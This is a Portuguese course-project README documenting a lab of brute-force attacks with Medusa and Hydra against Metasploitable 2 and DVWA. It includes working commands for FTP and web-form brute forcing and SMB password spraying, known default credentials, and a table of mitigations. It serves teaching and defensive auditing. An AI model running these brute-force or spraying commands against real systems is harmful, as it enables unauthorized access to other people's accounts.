# Ataques de Força Bruta com Medusa e Kali Linux

> Desafio de Projeto — **DIO** · Trilha de Segurança / Red Team
> Autor: **Amon César Torres de Araújo** ([@AmonTorres](https://github.com/AmonTorres))

Implementação, documentação e compartilhamento de um laboratório prático de **ataques de força bruta** usando **Kali Linux** e a ferramenta **Medusa** contra ambientes deliberadamente vulneráveis (**Metasploitable 2** e **DVWA**), com foco em entender os ataques **e** as medidas de prevenção.

> ⚠️ **Aviso legal / ética**
> Todo o conteúdo deste repositório foi executado em um **laboratório isolado**, em VMs próprias, em **rede interna (host-only)**, sem acesso à internet. Ataques de força bruta contra sistemas, redes ou serviços de terceiros **sem autorização expressa por escrito são crime** (no Brasil, Lei nº 12.737/2012 — "Lei Carolina Dieckmann" — e Lei nº 14.155/2021). Use este material **apenas** para estudo e em ambientes controlados que você tem permissão para testar.

---

## 📑 Índice

1. [Objetivos de aprendizagem](#-objetivos-de-aprendizagem)
2. [Arquitetura do laboratório](#-arquitetura-do-laboratório)
3. [Montagem do ambiente](#-montagem-do-ambiente)
4. [Reconhecimento (Nmap)](#-reconhecimento-nmap)
5. [Wordlists](#-wordlists)
6. [Cenário 1 — Força bruta em FTP](#-cenário-1--força-bruta-em-ftp-medusa)
7. [Cenário 2 — Força bruta em formulário web (DVWA)](#-cenário-2--força-bruta-em-formulário-web-dvwa)
8. [Cenário 3 — Password spraying em SMB](#-cenário-3--password-spraying-em-smb)
9. [Validação dos acessos](#-validação-dos-acessos)
10. [Medidas de mitigação](#-medidas-de-mitigação)
11. [Estrutura do repositório](#-estrutura-do-repositório)
12. [Referências](#-referências)

---

## 🎯 Objetivos de aprendizagem

- Compreender ataques de **força bruta** em diferentes serviços (FTP, Web, SMB);
- Utilizar **Kali Linux** e **Medusa** para auditoria de senhas em ambiente controlado;
- Documentar processos técnicos de forma clara e reproduzível;
- Reconhecer vulnerabilidades comuns e **propor mitigações**;
- Usar o **GitHub como portfólio técnico**.

---

## 🧭 Arquitetura do laboratório

Duas máquinas virtuais no **VirtualBox**, conectadas por uma **rede interna / host-only** (sem saída para a internet):

```
          Rede host-only  (vboxnet0 — 192.168.56.0/24)
      ┌───────────────────────────┬───────────────────────────┐
      │                           │                           │
┌─────┴──────────┐        ┌───────┴────────────┐
│  Kali Linux    │        │  Metasploitable 2   │
│  (Atacante)    │  ───>  │  (Alvo vulnerável)  │
│ 192.168.56.102 │        │   192.168.56.101    │
│ medusa, nmap,  │        │ FTP · SMB · DVWA    │
│ hydra          │        │ (Apache/MySQL)      │
└────────────────┘        └─────────────────────┘
```

| Papel      | Sistema          | IP (lab)         | Ferramentas / serviços          |
|------------|------------------|------------------|---------------------------------|
| Atacante   | Kali Linux       | `192.168.56.102` | `medusa`, `hydra`, `nmap`, `smbclient` |
| Alvo       | Metasploitable 2 | `192.168.56.101` | FTP (vsftpd 2.3.4), SMB (Samba 3), DVWA (Apache/PHP/MySQL) |

> Ajuste os IPs conforme a sua rede host-only (o meu adaptador ficou em `192.168.56.0/24`).

---

## 🛠 Montagem do ambiente

### 1. Rede host-only no VirtualBox
- **Arquivo → Ferramentas → Network Manager → Host-only Networks → Create** (ex.: `vboxnet0`, `192.168.56.1/24`).
- Em cada VM: **Configurações → Rede → Adaptador 1 → Conectado a: Rede host-only** (`vboxnet0`).
- Deixe o DHCP da host-only ativo **ou** configure IPs estáticos.

### 2. Metasploitable 2 (alvo)
- Download oficial: <https://sourceforge.net/projects/metasploitable/>
- Importe/aponte o `.vmdk` no VirtualBox (SO: Linux / Ubuntu 64-bit).
- Login padrão: **`msfadmin` / `msfadmin`**.
- Descubra o IP com `ifconfig` (interface `eth0`).

### 3. Kali Linux (atacante)
```bash
sudo apt update
sudo apt install -y medusa hydra nmap smbclient
medusa -h        # confirma instalação e lista módulos com: medusa -d
```

---

## 🔍 Reconhecimento (Nmap)

Antes de atacar, identifique o alvo e as portas abertas.

```bash
# Descobrir hosts ativos na rede host-only
nmap -sn 192.168.56.0/24

# Varredura de serviços e versões no alvo
nmap -sV -p 21,139,445,80 192.168.56.101

# Varredura completa (opcional)
nmap -sV -O 192.168.56.101
```

Saída esperada (resumida) no Metasploitable 2:

```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X
```

> 📸 Capture a saída do Nmap em `images/01-nmap.png`.

---

## 📂 Wordlists

Wordlists **didáticas e pequenas** (propositalmente), em [`wordlists/`](wordlists/):

- [`usuarios.txt`](wordlists/usuarios.txt) — usuários comuns + os conhecidos do Metasploitable 2;
- [`senhas.txt`](wordlists/senhas.txt) — senhas fracas/padrão mais usadas.

O Kali também traz listas maiores, úteis para comparação:
```bash
ls -lh /usr/share/wordlists/            # ex.: rockyou.txt (descompacte o .gz)
gunzip /usr/share/wordlists/rockyou.txt.gz
```

---

## 🧪 Cenário 1 — Força bruta em FTP (Medusa)

O Metasploitable 2 roda **vsftpd 2.3.4** com a conta `msfadmin:msfadmin`.

**Opções do Medusa usadas:**
| Flag | Significado |
|------|-------------|
| `-h` | host alvo (ou `-H arquivo` para vários) |
| `-U` | arquivo de usuários (ou `-u` para um único) |
| `-P` | arquivo de senhas (ou `-p` para uma única) |
| `-M` | módulo/protocolo (`ftp`, `smbnt`, `http`, …) |
| `-t` | threads em paralelo |
| `-f` | para no primeiro login válido por host |
| `-O` | arquivo de log de saída |

```bash
medusa -h 192.168.56.101 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp -t 4 -f -O resultados_ftp.log
```

Linha de **sucesso** esperada:
```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

Script pronto: [`scripts/brute_ftp.sh`](scripts/brute_ftp.sh)
> 📸 `images/02-medusa-ftp.png`

---

## 🧪 Cenário 2 — Força bruta em formulário web (DVWA)

### Preparando o DVWA
1. Acesse `http://192.168.56.101/dvwa/` → login inicial **`admin` / `password`**.
2. Em **DVWA Security**, deixe o nível em **Low** para o exercício.
3. A página de **Brute Force** envia um **GET** com `username`, `password` e `Login=Login`.

### Capturando o cookie de sessão
A automação precisa do cookie `PHPSESSID` (e `security=low`). Pegue no navegador (DevTools → Application → Cookies) ou via `curl`.

### Opção A — Hydra (recomendado para formulário web)
O Medusa tem suporte limitado a formulários; para HTTP form o **Hydra** é mais prático:

```bash
hydra -l admin -P wordlists/senhas.txt 192.168.56.101 \
  http-get-form "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect.:H=Cookie: PHPSESSID=SEU_SESSID; security=low"
```
- `^USER^` / `^PASS^` → substituídos pela wordlist;
- a string após o 2º `:` é a **mensagem de falha** (se ela **não** aparecer, o login funcionou).

Resultado esperado: `admin : password`.

### Opção B — Medusa (módulo web-form)
```bash
medusa -h 192.168.56.101 -u admin -P wordlists/senhas.txt -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"GET?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect." -t 2
```
> O módulo `web-form` varia entre versões do Medusa; se não estiver disponível, use a **Opção A**. Ambas demonstram o mesmo conceito.

Script pronto: [`scripts/brute_dvwa.sh`](scripts/brute_dvwa.sh)
> 📸 `images/03-dvwa-bruteforce.png`

---

## 🧪 Cenário 3 — Password spraying em SMB

**Password spraying** = testar **uma** (ou poucas) senha(s) contra **muitos** usuários, evitando bloqueios por tentativas.

### Enumeração de usuários
```bash
# Lista compartilhamentos e, em versões antigas do Samba, enumera usuários
enum4linux -U 192.168.56.101
smbclient -L //192.168.56.101/ -N
```

### Spraying com Medusa (módulo smbnt)
```bash
# Uma senha contra vários usuários (-p)
medusa -h 192.168.56.101 -U wordlists/usuarios.txt -p msfadmin \
       -M smbnt -t 4 -O resultados_smb.log

# Variante: wordlist completa de senhas
medusa -h 192.168.56.101 -U wordlists/usuarios.txt -P wordlists/senhas.txt \
       -M smbnt -t 4 -f -O resultados_smb.log
```

Sucesso esperado:
```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

Script pronto: [`scripts/brute_smb.sh`](scripts/brute_smb.sh)
> 📸 `images/04-medusa-smb.png`

---

## ✅ Validação dos acessos

Confirme que as credenciais encontradas realmente funcionam:

```bash
# FTP
ftp 192.168.56.101          # login: msfadmin / msfadmin

# SMB
smbclient //192.168.56.101/tmp -U msfadmin

# DVWA — fazer login no navegador com admin / password
```
> 📸 `images/05-validacao.png`

---

## 🛡 Medidas de mitigação

| Vetor | Como se defender |
|-------|------------------|
| **Senhas fracas** | Política de senhas fortes (tamanho ≥ 12, complexidade), proibir senhas padrão e reutilizadas. |
| **Força bruta** | **Rate limiting** e **account lockout** (ex.: `fail2ban`, bloqueio após N tentativas), *backoff* progressivo. |
| **FTP** | Substituir por **SFTP/FTPS**, desativar login anônimo, restringir por IP, usar chaves. |
| **Web (DVWA)** | **CAPTCHA**, MFA, mensagens de erro genéricas, monitorar `/var/log`, WAF. |
| **SMB** | Desativar SMBv1, exigir autenticação e assinatura, segmentar rede, remover contas padrão. |
| **Geral** | **MFA/2FA**, monitoramento de logs (`/var/log/auth.log`, `/var/log/secure`), alertas de SIEM, princípio do menor privilégio. |

> O próprio Medusa é uma ferramenta de **auditoria defensiva**: rode-o contra seus próprios sistemas para encontrar senhas fracas **antes** que um atacante o faça.

---

## 🗂 Estrutura do repositório

```
dio-medusa-brute-force/
├── README.md                 # esta documentação
├── wordlists/
│   ├── usuarios.txt          # usuários para teste
│   └── senhas.txt            # senhas fracas/padrão
├── scripts/
│   ├── recon.sh              # varredura Nmap do alvo
│   ├── brute_ftp.sh          # força bruta FTP (Medusa)
│   ├── brute_smb.sh          # password spraying SMB (Medusa)
│   └── brute_dvwa.sh         # força bruta no formulário DVWA (Hydra)
└── images/                   # capturas de tela (adicione as suas)
    └── README.md
```

---

## 📚 Referências

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação](https://github.com/jmk-foofus/medusa/wiki)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2 (SourceForge)](https://sourceforge.net/projects/metasploitable/)
- [Nmap — Manual Oficial](https://nmap.org/book/man.html)
- [Documentação do GitHub](https://docs.github.com/)

---

*Projeto desenvolvido como entrega do desafio da DIO. Conteúdo exclusivamente educacional, executado em laboratório isolado.*
